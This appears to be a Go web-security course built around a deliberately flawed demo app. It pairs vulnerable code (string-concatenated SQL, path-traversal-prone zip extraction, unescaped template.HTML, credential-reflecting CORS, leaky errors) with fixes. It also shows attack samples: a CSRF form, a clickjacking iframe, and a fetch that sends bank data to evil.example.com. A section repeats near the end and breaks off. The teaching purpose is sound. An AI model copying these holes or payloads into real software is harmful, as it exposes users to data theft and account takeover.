# Learn web security in Go

## OWASP

### Learning Goals

Understand the most common web security vulnerabilities and how they work.

- Learn to use security resources and techniques like [STRIDE](https://cheatsheetseries.owasp.org/cheatsheets/Threat_Modeling_Cheat_Sheet.html#threat-identification) and the [OWASP Top 10](https://top10.owasp.org/2025/0x00_2025-Introduction/).
- Gain hands-on experience fixing insecure code in a Go app.

### Why web security

As soon as your app is publicly reachable, automated bots can scan it for weaknesses. Even a small app can be a target. Just because you don't have many users doesn't mean data exposure is "something to worry about later." Security is non-negotiable, no matter your scale.
Most successful attacks exploit simple, sloppy mistakes:

- Weak authentication
- Insecure defaults
- Forgotten debug routes
- Outdated dependencies

```sh
go run ./cmd/seed
go run ./cmd/server
```

### Security consequences

Everyone says "security is the most important thing," but what are the real consequences of getting it wrong?

Sometimes companies get away with sloppy security... and sometimes they don't. When things go wrong, the consequences extend far beyond the engineering resources spent to fix the vulnerable code. For example:

- A SQL injection exposes 10,000 email addresses and order histories.
  - Your engineering team investigates the breach and closes the vulnerability.
  - Your legal and privacy teams determine whether affected users or regulators must be notified.
  - Your customer support team handles a flood of worried users.
  - Your company loses customer trust and future sales.

- An XSS bug lets an attacker run code in users' browsers. The attacker may steal sensitive data or act as those users.
  - Your security team investigates which accounts were affected and cuts off the attacker's access.
  - Your support team helps users restore control of their accounts.

### OWASP top 10

[OWASP](https://owasp.org/) (the Open Worldwide Application Security Project) publishes a new list of critical web application security risks every few years. The [OWASP Top 10:2025](https://top10.owasp.org/2025/0x00_2025-Introduction/) combines contributed application-testing data with a survey of security practitioners. It's based on real-world data!

- A01: Broken Access Control – Users can do things they shouldn't be allowed to do.
- A02: Security Misconfiguration – The system is deployed or configured in an unsafe way.
- A03: Software Supply Chain Failures – Vulnerabilities enter through outdated or compromised third-party libraries or build tools.
- A04: Cryptographic Failures – Sensitive data is exposed because cryptographic protections are missing or misused.
- A05: Injection – Untrusted input is treated as executable instructions.
- A06: Insecure Design – The system's design lacks the controls needed to resist attacks.
- A07: Authentication Failures – The system doesn't reliably verify who a user is.
- A08: Software or Data Integrity Failures – The application trusts software or data without verifying its integrity.
- A09: Security Logging and Alerting Failures – Attacks happen without triggering the records or alerts needed for a response.
- A10: Mishandling of Exceptional Conditions – Unexpected conditions expose details, bypass controls, or leave the system in a bad state.

#### NoSniff

Missing browser security headers are a concrete example of A02: Security Misconfiguration. One of the simplest headers to add is [X-Content-Type-Options](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/X-Content-Type-Options): nosniff.

This header tells browsers to respect a response's declared [Content-Type](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Type) instead of guessing from its contents.

This helps prevent security vulnerabilities related to MIME sniffing. For example, without nosniff, a browser might treat attacker-controlled content as executable code despite its declared type!

Bearly Secure composes global middleware around its main [http.Handler](https://pkg.go.dev/net/http#Handler). Middleware can set the header before passing the request to the next handler, which applies the policy to both application routes and static files.

```go
func setNoSniff(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("X-Content-Type-Options", "nosniff")
		next.ServeHTTP(w, r)
	})
}
```

### How Attackers Think

When attackers target a web application, they're usually after:

- Money: Theft through payments, refunds, or extortion
- Data: Email addresses, names, and credentials to abuse or sell
- Access: Control of powerful accounts or admin panels
- Disruption: Making a service unreliable for notoriety or competitive advantage

Attackers don't have to use your front-end interface or obey its client-side restrictions. They can interact with your back end directly. Just because your website's UI hides the "Delete All Users" button for non-admins doesn't mean an attacker can't send a direct DELETE request to your /users endpoint using curl or Postman.

## Authentication

### Authentication and authorization

Successful authentication changes a request's security context, but it doesn't make the input trustworthy. Just because you're authenticated on Boot.dev doesn't mean we're going to let you change someone else's username!

The server still needs authorization checks before returning private data or allowing protected actions. That said, an attacker who steals an active session credential can use the victim's permissions. Authentication is a high-value target!

```go
func NormalizeEmail(email string) string {
	return strings.ToLower(strings.TrimSpace(email))
}
```

### Stateless vs. Stateful Authentication

Whenever a web server receives a request, it first needs to answer:

_Is this request coming from an authenticated user?_

Requests typically carry proof-of-authentication through stateless tokens or stateful sessions.

#### Stateless Authentication

Every request carries a credential that the server can validate without looking up a server-side session record. Typically:

- After successful login, the server issues a signed token to the client.
- The client sends the signed token with each request.
- The server accepts or rejects the request based on the token without loading a session record.

Sure, the server may still load user data, but "stateless" means the actual token validation doesn't depend on any stored session state. Many stateless systems use bearer tokens encoded as JWTs, and anyone who gets ahold of one can use it until it expires.

#### Stateful Authentication

The server remembers you. Typically:

- After successful login, the server creates a session record and sends a secret session identifier to the client
- The client sends the secret session identifier with future requests.
- The server accepts or rejects the request after checking if the session identifier maps to a valid session record (usually in a database or in-memory store).

#### Pros and Cons

Stateless token validation:

- Avoids a server-side session lookup during token validation (simplifies scaling and reduces latency)
- Makes immediate per-token revocation harder (unless it also checks shared state)

Stateful sessions:

- Require a session store that all application instances can consult (can be slower and more complex to scale)
- Allow the server to easily revoke a session immediately by invalidating its record

### What Are Sessions?

An authenticated session is created when a user successfully logs in. It's a record stored on the server that says "When a user presents this session ID, let them access this account while the session is valid."

In a typical browser flow, the client stores and sends that ID in a cookie, and the server re-checks it against the session in the database on every request.

#### Session IDs

A session ID is a reference to server-side data (often a row in a sessions table) that stores:

- A unique ID for the session (id, which is secret and given to the client)
- Which user authenticated (user_id)
- When the session expires (expires_at)
- Whether the session has been revoked (revoked_at, can be NULL if the session is still valid)

```go
func (handler *Handler) Page(responseWriter http.ResponseWriter, request *http.Request) {
	current, ok := handler.requireAuth(responseWriter, request)
	if !ok {
		return
	}

	handler.logger.Event("account_accessed", map[string]any{
		"userId":    current.User.ID,
		"email":     current.User.Email,
		"expiresAt": current.Session.ExpiresAt,
	})

	if err := handler.renderPage(responseWriter, http.StatusOK, current, ""); err != nil {
		handler.internalError(responseWriter, request, err)
	}
}
```

### What Are Cookies?

Cookies are small name-value pairs that a browser stores and sends with matching HTTP requests. Many web applications happen to store session IDs in cookies, but they're totally different concepts. A cookie contains:

- A name, like: bootdev_session_id
- A value, like: 7f3c9a21d84e4b6fa2c18e57b9034d6a
- Optional attributes like:
  - Secure (sent only over HTTPS, with a localhost exception)
  - HttpOnly (unavailable to document.cookie)
  - SameSite (restricts cross-site sending)

#### Full Cookie Auth Flow

- The user logs in with their username and password.
- The server verifies the credentials and creates a session for that user.
- The server sends a response with a Set-Cookie header with the session ID.
- The browser stores the cookie.
- The user makes a request to post a comment, and the browser automatically sends the session cookie with the request.
- The server reads the cookie, loads the session, and checks that it's still valid. If it is, the hot-take is posted.

```go
func SetCookie(responseWriter http.ResponseWriter, session accounts.Session) {
	http.SetCookie(responseWriter, &http.Cookie{
		Name:    CookieName,
		Value:   session.Token,
		Path:    "/",
		Expires: session.ExpiresAt,
	})
}
```

### Cookie Security

From the server's point of view, cookies are convenient. From an attacker's point of view, session cookies are exploitable.

If an attacker steals a bearer session cookie and reuses it, the server (usually) can't tell those requests apart from the user's. Some common mistakes are:

- If a session cookie is readable through document.cookie, injected JavaScript can steal it.
- If a session cookie is sent over plain HTTP, an attacker who can observe the connection can capture it.
- If a cookie has an unnecessarily broad domain or long expiration, an attacker has more opportunities to steal and reuse it.
- If the browser attaches a cookie to a malicious cross-site request, cross-site request forgery (CSRF) is possible... which we'll talk about later.

#### Cookie Security Flags

Modern browsers give us tools to limit how cookies behave. The most important ones are:

- HttpOnly (boolean): Prevents JavaScript from reading the cookie through document.cookie.
- Secure (boolean): Sends the cookie only over HTTPS (and localhost, for development).
- SameSite (Strict, Lax, None): Restricts when the browser sends the cookie with cross-site requests. Strict is the most restrictive. Lax also permits top-level cross-site navigations using safe methods, which many login flows need.

```go
func SetCookie(responseWriter http.ResponseWriter, session accounts.Session) {
	http.SetCookie(responseWriter, &http.Cookie{
		Name:     CookieName,
		Value:    session.Token,
		Path:     "/",
		Expires:  session.ExpiresAt,
		HttpOnly: true,
		Secure:   true,
		SameSite: http.SameSiteLaxMode,
	})
}

func ClearCookie(responseWriter http.ResponseWriter) {
	http.SetCookie(responseWriter, &http.Cookie{
		Name:     CookieName,
		Path:     "/",
		Expires:  time.Unix(0, 0),
		MaxAge:   -1,
		HttpOnly: true,
		Secure:   true,
		SameSite: http.SameSiteLaxMode,
	})
}
```

### Session Lifetime

Once a user is authenticated, the next question isn't "Who are you?" It's:

How long should I keep trusting you?

...which is answered by session timeouts, expiration, and revocation.

#### Session Expiration

Every session should have a server-enforced expiration, commonly stored in an expires_at column. Without a well-defined lifetime:

- A stolen session may remain useful for far too long.
- Old, still-valid sessions accumulate across devices.
- Clearing one browser's cookie can leave copied session IDs valid on the server.

The server must enforce the expiration. A client-side expiration timestamp helps the browser know when to discard its copy, but an attacker can always bypass browser behavior.

#### So... Short Sessions?

As you can expect, there's a tradeoff here. Short-lived sessions reduce the time an attacker can reuse a stolen session, but they also force users to reauthenticate more often, which is annoying.

Long-lived sessions are more convenient, but they increase the damage window when they're stolen.

There's no single "correct" duration. The right choice depends on what the user is doing, the device, and the damage a stolen session could cause. Applications often combine two limits:

- An inactivity timeout ends a session after no activity, for example, 24 hours.
- An overall timeout caps the session's total lifetime, for example, 30 days.

#### Revoking Sessions

Expiration isn't enough. You and your users need to be able to revoke access when you suspect a session may be hijacked. Revoking a session means invalidating it immediately. There are also times when a server should automatically revoke sessions, like when a user logs out. It's not enough to just clear the browser cookie.

This is where stateful sessions shine. A server can revoke a session by invalidating its record. A self-contained stateless token can't be individually revoked. That problem can be mitigated (but not eliminated) by short token lifetimes and refresh tokens that can be revoked.

#### Password reset

We all forget passwords. So, as developers, we have no choice but to offer password recovery. But with that come some pretty big risks.

Instead of authenticating with their password (because they presumably forgot it), the user proves control of something else: in most cases, their email inbox. So, now their email address is just as viable an attack vector as the password itself!

##### How Password Resets Work

- The user requests a password reset.
- The server generates a random token, puts it in a link and (usually) emails it to the user.
- The user opens the link, and the server validates the token.
- The user sets new password for the account.

##### Where's the Danger?

Most reset vulnerabilities come from several predictable mistakes:

- Tokens that are guessable
- Tokens that never expire
- Tokens that can be reused
- Tokens not tied to a specific user

Tokens leaked through logs, analytics, browser history, or referrer headers

### Broken Password Reset Flow

A password reset flow can do everything right – use strong, short-lived, single-use tokens – and still leak account information. If the reset request tells a user: _No account found for that email address_.

#### Neutral Responses

Password reset request pages should return the same public status and message whether or not the email exists: _If an account exists for that email, we'll send a reset link shortly_.

### OAuth 2.0

OAuth 2.0 lets users grant your app limited access to another service without sharing their password with your app.
It's delegated authorization: a user allows your app to act on their behalf.

#### OAuth Is Not Authentication

An OAuth access token tells a resource server:

"This app is allowed to access these resources on behalf of this user."

An access token isn't a standardized identity assertion for logging the user into your app. It can be used as part of a larger authentication system, but it requires additional work. For standardized identity verification, you can use OpenID Connect (OIDC), an identity layer built on OAuth 2.0.

#### OAuth Roles

- Resource owner: The user granting access
- Client: Your application
- Authorization server: Authenticates the user, obtains authorization, and issues tokens
- Resource server: The API that accepts access tokens and protects the user's data

#### The Authorization Code Flow

- Your app creates a one-time state value bound to the browser transaction and a PKCE verifier and challenge.
- Your app redirects the browser to the authorization server with the requested scopes, state, and PKCE challenge.
- The user authenticates with the authorization server and approves the requested access.
- The authorization server redirects the browser back to your registered callback URI with a short-lived authorization code and the state value.
- Your app verifies that state matches the browser transaction, then exchanges the code and PKCE verifier for an access token from the authorization server.
- Your app uses the access token to call the resource server.

#### Scopes

Scopes define what access you're requesting, for example:

- read:user
- email
- repo

Request the minimum scopes required. Overbroad scopes increase the blast radius if a token is stolen.

#### Token Types

There are two main types of tokens in OAuth 2.0: access tokens and refresh tokens:

- Access tokens: Are typically short-lived and authorize direct calls to a resource server.
- Refresh tokens: Are typically longer-lived and are used to obtain new access tokens without requiring the user to re-authenticate.

### SAML and OIDC

Enterprise systems often need single sign-on (SSO): a way for users to authenticate once with an identity provider (IdP) and access multiple applications.

SAML 2.0 and OpenID Connect (OIDC) support SSO through federated identity. Your app relies on the IdP to authenticate the user, then validates a protocol message from it.

#### SAML vs. OIDC

SAML is widely used for legacy enterprise SSO. It uses XML documents called assertions to tell your app, the service provider, what the IdP verified about the user.

OIDC is an identity layer built on OAuth 2.0. Its ID tokens are JWTs, and the protocol fits naturally into web, mobile, and API architectures that already use OAuth.

Both solve the same SSO problem with different message formats, flows, and validation rules.

##### How They Work

SAML flow:

- The user visits your app.
- Your app redirects the user to the IdP.
- The user logs in with the IdP.
- The IdP returns a SAML response through the browser to your app's assertion consumer service (its SAML callback endpoint).
- Your app validates the response and assertion before creating a local session.

OIDC flow:

- The user visits your app.
- Your app generates a fresh nonce (a one-time random value), saves it for this login attempt, and redirects the user to the IdP with that nonce, state, and a PKCE challenge.
- The user logs in with the IdP.
- The IdP redirects back with an authorization code.
- Your app verifies the callback and exchanges the code for tokens, including an ID token containing that nonce.
- Your app validates the ID token before creating a local session, checking that its nonce matches the value saved for this login. If the nonce is missing or different, your app rejects the token.

### API Keys

API keys are often used to authenticate programmatic requests. They're not user sessions or OAuth tokens: they're often long-lived bearer credentials, which makes them very dangerous if leaked.

#### Common Ways API Keys Leak

Hard-coded in source repositories

- Logged during debugging
- Stored in frontend JavaScript
- Pasted into Slack messages
- Committed in .env files

#### Generating Secure Keys

Keys must be cryptographically random and long enough to resist guessing. Thirty-two random bytes (256 bits) is a strong default.

```go
keyBytes := make([]byte, 32)
if _, err := rand.Read(keyBytes); err != nil {
  return "", err
}
apiKey := hex.EncodeToString(keyBytes)
```

#### Secure Storage

If your service only needs to verify incoming keys, store a hash of each high-entropy key rather than the plaintext. Go's crypto/sha256 package can produce that fixed-length digest:

```go
func hashAPIKey(apiKey string) string {
  digest := sha256.Sum256([]byte(apiKey))
  return hex.EncodeToString(digest[:])
}
```

#### Key Rotation

Rotate keys:

- Immediately after suspected compromise
- When the client or owner no longer needs access
- Before expiration or on the schedule required by your risk policy

### Reauthentication

Not all actions deserve the same level of trust. Viewing your profile? Low risk. Changing your password? High risk.

Reauthentication asks a logged-in user for fresh proof of identity again before they perform a particularly sensitive action. Step-up authentication goes further by raising the session's assurance level, like requiring an additional or stronger factor.

Someone with a stolen session cookie may be able to access the account, but they should not be able to change its email address without also knowing the current password.

#### When to Reauthenticate

Good candidates for reauth/step-up auth include:

- Changing passwords, email, or MFA settings
- Transferring money or updating payment methods
- Resetting MFA or generating recovery codes
- Responding to unusual device or location signals

## Multi-Factor

### Multi-Factor authentication

A stolen password shouldn't be enough to take over an account. If a password is your only barrier, an attacker who nabs it is in.

Multi-factor authentication (MFA) requires proof from two or more distinct factor types:

- Something you know: A password or PIN
- Something you have: A device containing an authenticator secret, like a phone or security key
- Something you are: A biometric characteristic, like a fingerprint or face

A password plus a PIN... is still weak. Both are "something you know." We need to mix factor types. A physical security key is a good second factor for a password because it's "something you have." A fingerprint or face can activate an authenticator, but a biometric characteristic isn't an authenticator by itself.

### TOTP

TOTP (Time-Based One-Time Password) generates short-lived codes from a shared secret and the current time. The codes are usually six digits and rotate on a 30-second time step.

Its appeal is low friction: it works offline in an authenticator app and doesn't require a separate hardware security key.

#### How TOTP Works

TOTP is built on a unique shared secret known to both the server and the user's authenticator. Both sides independently compute the expected code for the current time step. Here's some pseudocode. Assume that sharedSecret is stored on the server and in the user's authenticator app, and userSuppliedCode is the code the user entered during login:

### Hardware Tokens

A hardware token is a physical authenticator that proves possession of a secret stored on the device. Some display one-time codes. FIDO security keys instead connect to a computer or phone and use public-key cryptography to sign a challenge.

### Passkeys

A passkey is a FIDO credential (similar to a good hardware key) designed to outright replace a password. Instead of being on a physically separate device, it typically lives directly on the user's phone or computer.

### Account Recovery

Strong MFA doesn't do much good if an attacker can bypass it through an easier recovery path. Account recovery restores control after a user loses the authenticators needed to sign in, and it has to answer a tough question:

How do we restore access without making it easy for attackers to exploit the recovery process?

Email recovery is not automatically insecure. A strong, short-lived recovery code sent to a previously verified address can be appropriate in some cases. But an email-only bypass can be too weak for a high-risk account.

## Authorization

### Principle of Least Privilege

In web security, you're gonna hear about the principle of least privilege all the time. In basic terms:

Give users and systems only the access they need and nothing more.

Every permission is a potential liability. Over-privileged accounts can turn small mistakes into major breaches.

### Preventing Broken Access Control

Authentication answers the question, "Who are you?" Authorization answers "What are you allowed to do?"

Broken access control happens when the server forgets to ask that second question. It's usually a careless mistake, not some clever Linux-kernel exploit:

- A route checks that you're logged in, but not what you can access.
- A route trusts a role specified by the client.
- A route uses an ID provided in the URL, but never verifies the user owns that resource.

## Injection

### SQL Injection

Injection refers to a category of vulnerabilities where untrusted input is treated as instructions.

Instead of being handled as ordinary data, user input gets executed by a database, shell, or template engine. Injection is a major application-security risk and is A05 in the OWASP Top 10:2025.

The consequences can be ugly. An attacker might read protected data, DROP database tables, or execute arbitrary commands on the server. A single injection bug can compromise an entire application and its data.

```go
email := request.URL.Query().Get("email")
query := `
  SELECT id, email, plan
  FROM customers
  WHERE email = '` + email + `'`
rows, err := database.QueryContext(request.Context(), query)
```

### Fixing SQL Injection

The best defense against SQL injection is to parameterize every untrusted value. A parameterized query sends SQL text and values to the database separately:

```go
rows, err := database.QueryContext(
    ctx,
    "SELECT id, name FROM products WHERE name LIKE ? LIMIT ?",
    "%"+query+"%",
    maxResults,
)
```

### Injection Beyond SQL

While SQL injection is the most famous kind of injection attack, it's far from the only kind. Anywhere that code is built dynamically from user input is a potential injection target:

- Shell commands: building a shell command from untrusted input with exec.Command("sh", "-c", ...)
- Template engines: evaluating user input as template source or expressions
- Search filters and expressions: query languages that accept user-defined operators

Any input that should be data, but can be interpreted as instructions is an injection risk.

### Safe Validation and Sanitization

User input is untrusted. I know we've been over this... sorry to beat a dead horse... but it's worth repeating.

### Validation vs. Sanitization

Two key practices here are validation and sanitization, and they solve different problems.

- Validation asks: is this input allowed? It usually happens at the application boundary, when input first arrives. Invalid requests get rejected immediately.
- Sanitization deliberately transforms input according to a defined content policy. For example, a rich-text sanitizer might remove tags and attributes the application doesn't support.

Sanitization is different from context-specific escaping or encoding. HTML escaping, shell argument handling, and similar defenses belong deeper in the logic where the application knows how the value is being used. Validation usually happens earlier, and complements those defenses; it does not replace them.

#### Validate, Then Reject

For most user-provided data, the safest pattern is explicit validation followed by a hard reject on failure.

Imagine a user registration endpoint that accepts a username, limited to 20 alphanumeric characters. The endpoint could "sanitize" the input by dropping any invalid characters and applying a length cap:

```go
var invalidUsernameCharacters = regexp.MustCompile(`[^a-zA-Z0-9]`)

cleanedName := invalidUsernameCharacters.ReplaceAllString(username, "")
if len(cleanedName) > 20 {
  cleanedName = cleanedName[:20]
}
```

But that doesn't make much sense... the user's input has been silently changed! You're going to create them a username they didn't type in?!? Bad. In this case, it would be simpler and safer to simply return an error on misshapen input:

```go
var usernamePattern = regexp.MustCompile(`^[a-zA-Z0-9]{3,20}$`)

func isValidUsername(input string) bool {
  return usernamePattern.MatchString(input)
}

username := request.FormValue("username")
if !isValidUsername(username) {
  http.Error(responseWriter, "Invalid username", http.StatusBadRequest)
  return
}
```

### When to Sanitize

Of course, there are times when sanitization makes sense. For example, you might want to remove trailing and leading whitespace from the username input silently, as most users expect that behavior. But you still should have a validation step that rejects invalid ones.

For example, you might use it when:

- Sanitizing rich text fields (comments, posts) that allow a limited set of formatting options like bold and italics
- Removing unsupported control characters from text that will be stored or processed
- Escaping characters that won't render correctly in your chosen output format (e.g., replacing \n with <br> in HTML)

#### Sanitize to a Policy

Here's a "create comment" handler that validates input, sanitizes it to a small allowlist of HTML tags, and saves it:

```go
content := request.FormValue("content")
if utf8.RuneCountInString(content) > 280 {
  http.Error(responseWriter, "Invalid content", http.StatusBadRequest)
  return
}

sanitizedContent := richTextPolicy.Sanitize(content)
if strings.TrimSpace(sanitizedContent) == "" {
  http.Error(responseWriter, "Empty content", http.StatusBadRequest)
  return
}

saveComment(sanitizedContent) // Error handling omitted for brevity.
responseWriter.WriteHeader(http.StatusCreated)
```

### Unsafe Archive Extraction

A ZIP archive is not a single document. It's a container whose entries each have a name like july/invoice.pdf. Extracting the archive means trusting those names enough to turn them into new file paths on your server.

... and that's dangerous when the archive came from a user.

#### Path Traversal

Imagine an invoice-processing service that extracts .zip archives of monthly invoices into a data/monthly-invoices directory on the server. A naïve extractor might join that directory with every entry name:

```go
for _, entry := range archive.File {
    destination := filepath.Join(extractionDirectory, entry.Name)
    // Write the entry to the destination dir
}
```

### Safe Archive Extraction

The fix for our file-path problems is to validate each entry name after resolving its destination path. We can use the relative path of the destination, starting from a trusted extraction root, to make sure it doesn't escape:

```go
relativePath, err := filepath.Rel(root, destination)
if err != nil ||
    relativePath == "." ||
    relativePath == ".." ||
    strings.HasPrefix(relativePath, ".."+string(filepath.Separator)) {
    return errors.New("archive entry escapes the extraction directory")
}
```

In Go, [filepath.Rel](https://pkg.go.dev/path/filepath#Rel) describes how to reach a destination from a given root. Since we want to accept only destinations that fall under the extraction directory, we reject paths that meet any of these conditions:

- The path is ., so the destination is the root itself (bad).
- The path is .., so the destination is the parent directory of the root (bad).
- The path starts with .. plus the platform's filepath.Separator, so the destination is outside the root (bad).

### LLM Prompt Injection

LLM prompt injection exploits the blurry line between trusted system instructions and untrusted user input.

### Limiting Tool Calls

Message roles are a good idea, but they do not outright prevent prompt injection. The only sure-fire way to eliminate risk is to design the system on the assumption that the model may follow malicious instructions, and then limit the damage it can do.

### Narrow Tool Interfaces

Limiting which tools a model can call still isn't enough. You should also narrow the interface of each tool.

### File Upload Security

File uploads accept large amounts of user-controlled data in formats that may later be parsed, served, or executed. A safe upload boundary cannot trust the filename or content type supplied by the client.

## Cross-Site Scripting (XSS)

Cross-Site Scripting (XSS) happens when user-controlled input becomes executable code in a browser. Instead of being treated as text, the input becomes part of the page and runs with that page's access.

Go's html/template package escapes ordinary strings for their HTML context. Bearly Secure bypasses that protection by marking each stored review as trusted HTML:

```go
view := reviewView{
    Review:   review,
    BodyHTML: template.HTML(review.Body),
}
```

HttpOnly at least takes one common XSS goal off the table because it prevents JavaScript from reading a cookie through document.cookie. Of course, that doesn't stop the injected script from reading page data or making authenticated same-origin requests as the victim.

### Fix Cross-Site Scripting

Go's html/template package performs contextual escaping. It tracks where a value appears and encodes an ordinary string for that context:

```go
<p>{{.ReviewBody}}</p>
<a href="{{.ProfileURL}}">Profile</a>
<script>
  const displayName = {{.DisplayName}};
</script>
```

### Cross-Site Request Forgery (CSRF)

Cross-Site Request Forgery (CSRF) happens when a browser is tricked into making a request the user didn't intend, using credentials the browser automatically includes.

Unlike XSS, CSRF does not require code execution in the target application. An attacker only needs a state-changing endpoint that trusts a session cookie:

```html
<form action="https://bank.example.com/transfers" method="post">
  <input type="hidden" name="recipient" value="attacker" />
  <input type="hidden" name="amount" value="500" />
  <button>Claim 500 free gems</button>
</form>
```

CSRF Tokens
A CSRF token proves that a state-changing request includes a secret issued by the application, not just a cookie the browser attached automatically.

The synchronizer token pattern stores a random token in the user's server-side session. Generate it with crypto/rand when the session is created:

```go
tokenBytes := make([]byte, 32)
if _, err := rand.Read(tokenBytes); err != nil {
    return err
}
csrfToken := base64.RawURLEncoding.EncodeToString(tokenBytes)
```

Render that token in each protected form:

```html
<input type="hidden" name="csrfToken" value="{{.CSRFToken}}" />
```

### Content Security Policy

A Content Security Policy (CSP) lets a server declare which resources a page is allowed to load and execute. A CSP doesn't replace escaping your output, but it can limit the damage if an injection attack succeeds.

It's set via the Content-Security-Policy response header on an HTML page. For example, a weak policy might allow inline scripts:

```js
Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline'
```

'unsafe-inline' allows every inline <script> block and event handler, including ones injected through XSS. Yuck.

Even an app that serves several types of its own assets, embeds a same-origin widget, and renders a QR code as a data: image could use a stricter policy like this:

```js
Content-Security-Policy: default-src 'self';
script-src 'self';
style-src 'self';
img-src 'self' data:;
frame-src 'self';
object-src 'none';
base-uri 'self';
form-action 'self'
```

This policy:

- Loads scripts and styles only from the app's origin.
- Allows same-origin images plus data: images.
- Allows same-origin iframes.
- Blocks plugins, injected base URLs, and form submissions to other origins.
- Blocks every inline script because script-src contains neither 'unsafe-inline' nor a nonce.

### Legitimate Inline Scripts

Moving all your own JavaScript into same-origin external files is usually the simplest way to keep a strict CSP. When a trusted inline script really has to stay inline, authorize just that one script with a per-response nonce.

Generate a fresh, unpredictable value for every HTML response:

```go
nonceBytes := make([]byte, 16)
if _, err := rand.Read(nonceBytes); err != nil {
    return err
}
nonce := base64.StdEncoding.EncodeToString(nonceBytes)
```

### Sandboxing iframe Elements

An iframe embeds another webpage inside the current page. Third-party widgets, ads, maps, and videos often use iframes, but an unrestricted iframe can give the embedded page waaaay more browser capabilities than it actually needs.

The HTML sandbox attribute removes capabilities from one embedded document:

```html
<iframe src="/shipping-widget.html" sandbox="allow-scripts"></iframe>
```

If the sandbox is empty, all restrictions are applied by default. Alternatively, you can grant back specific capabilities with space-separated keywords, for example:

- allow-scripts lets the framed page run JavaScript.
- allow-same-origin preserves the framed page's real origin, which may restore access to its cookies and local storage. If the frame and parent are same-origin, it also lets their scripts access each other's documents.
- allow-forms lets the framed page submit forms.
- allow-popups lets the framed page open new windows.

### Clickjacking

Clickjacking tricks a user into clicking on a real application that has been disguised (or hidden) inside an attacker's page.

The attacker might place a sensitive page underneath a fake button:

```html
<button>Claim free gems</button>

<iframe
  src="https://bank.example.com/confirm-transfer"
  style="opacity: 0; position: absolute; top: 0; left: 0;"
></iframe>
```

If the victim is signed in to bank.example.com, the framed page loads with their bank session. The attacker doesn't need to read the page, they just need to bait the victim into clicking on the fake button and triggering the real page's action.

### Same-Origin and Referrer Policies

The same-origin policy stops client-side JavaScript from reading data from another origin unless that origin explicitly allows it.

An origin combines scheme (https), host (api.example.com), and port (443), so changing any one of them changes the origin.

#### Cross-Origin Reads

Imagine a user is logged into https://bank.example.com, then visits an attacker-controlled sibling origin at https://evil.example.com. Without the same-origin policy, the attacker's page could do this:

```js
// make a request for account details using the user's
// signed-in session cookie
const response = await fetch("https://bank.example.com/account", {
  credentials: "include",
});
const account = await response.json();

// send the sensitive data back to the attacker's server
await fetch("https://evil.example.com/steal", {
  method: "POST",
  body: JSON.stringify(account),
});
```

### Cross-Origin Resource Sharing

Cross-Origin Resource Sharing (CORS) lets a server tell browsers which other origins may read its responses. It's a browser security mechanism, not authentication, and it doesn't stop requests from curl, server-side programs, or other non-browser clients.

### Route-Scoped CORS

CORS permission belongs only on routes intentionally available to other browser origins. Applying it globally can expose authenticated APIs.

Imagine middleware that reflects every origin and allows credentials:

```go
func permissiveCORS(next http.Handler) http.Handler {
    return http.HandlerFunc(func(responseWriter http.ResponseWriter, request *http.Request) {
        if origin := request.Header.Get("Origin"); origin != "" {
            responseWriter.Header().Set("Access-Control-Allow-Origin", origin)
            responseWriter.Header().Set("Access-Control-Allow-Credentials", "true")
        }
        next.ServeHTTP(responseWriter, request)
    })
}
```

### Security Header Middleware

Security headers let a server tell the browser which behavior to permit, but they're easy to configure inconsistently. Bearly Secure already has separate middleware for several policies. One focused middleware keeps the complete browser-security baseline together without adding a dependency just to set headers.

#### Add the Remaining Baseline

The existing CSP, nonce, framing, referrer, and nosniff policies need to remain intact. The consolidated middleware also adds narrow defaults:

- Cross-Origin-Opener-Policy: same-origin isolates the top-level browsing context from cross-origin openers.
- Cross-Origin-Resource-Policy: same-origin prevents other origins from loading the application's resources by default.
- Origin-Agent-Cluster: ?1 requests origin-keyed browser isolation.
- Legacy defensive headers disable DNS prefetching, browser download opening, cross-domain policy files, and obsolete XSS filtering.

## Data leaks

### Data leaks

An endpoint can pass every authorization check and still reveal more data than it should. Imagine an online bookstore that sends its full inventory records to every shopper:

```go
func booksHandler(responseWriter http.ResponseWriter, request *http.Request) {
    books, err := store.ListAllBooks(request.Context())
    if err != nil {
        http.Error(responseWriter, "Something went wrong", http.StatusInternalServerError)
        return
    }
    _ = json.NewEncoder(responseWriter).Encode(map[string]any{"books": books})
}
```

### Explicit Response Shapes

You should explicitly control what crosses the server-to-client boundary! A typed response shape gives you a stable public contract that doesn't grow just because the database model does:

```go
type bookResponse struct {
    ID     int64  `json:"id"`
    Title  string `json:"title"`
    Author string `json:"author"`
}

func toBookResponse(book Book) bookResponse {
    return bookResponse{
        ID:     book.ID,
        Title:  book.Title,
        Author: book.Author,
    }
}
```

### Sanitizing Error Messages

Error messages are for developers, but attackers love to read them too. Imagine a ticketing site that returns a failed SQL query and stack trace in the HTTP response anytime the checkout handler crashes. The attacker now knows table names, local file paths, and which library code to probe next.

Even if the error isn't directly exploitable, it gives the attacker a handy little map of the system.

Error leaks usually happen when diagnostic details meant for developers get passed straight into an HTTP response:

```go
// broken: returns developer diagnostics to the client
func writeInternalError(responseWriter http.ResponseWriter, err error) {
    http.Error(responseWriter, err.Error(), http.StatusInternalServerError)
}
```

#### Public Responses, Private Diagnostics

The client and your logs cross different trust boundaries. Users need a low-detail failure message and a safe next step. Developers need enough server-side context to debug.

```go
// fixed: logs the details and returns a generic response
func writeInternalError(responseWriter http.ResponseWriter, err error) {
    slog.Error("request failed", "error", err)
    http.Error(responseWriter, "Something went wrong", http.StatusInternalServerError)
}
```

The generic "Something went wrong" response is not about hiding that a failure happened. It's about keeping private diagnostics on the server, where they belong. You can often provide a safe next step, like "Please try again later" or "Contact support if the problem persists," but never include the raw stack trace.

### Sanitizing Error Messages

Error messages are for developers, but attackers love to read them too. Imagine a ticketing site that returns a failed SQL query and stack trace in the HTTP response anytime the checkout handler crashes. The attacker now knows table names, local file paths, and which library code to probe next.

Even if the error isn't directly exploitable, it gives the attacker a handy little map of the system.

Error leaks usually happen when diagnostic details meant for developers get passed straight into an HTTP response:

```go
// broken: returns developer diagnostics to the client
func writeInternalError(responseWriter http.ResponseWriter, err error) {
    http.Error(responseWriter, err.Error(), http.StatusInternalServerError)
}
```

#### Public Responses, Private Diagnostics

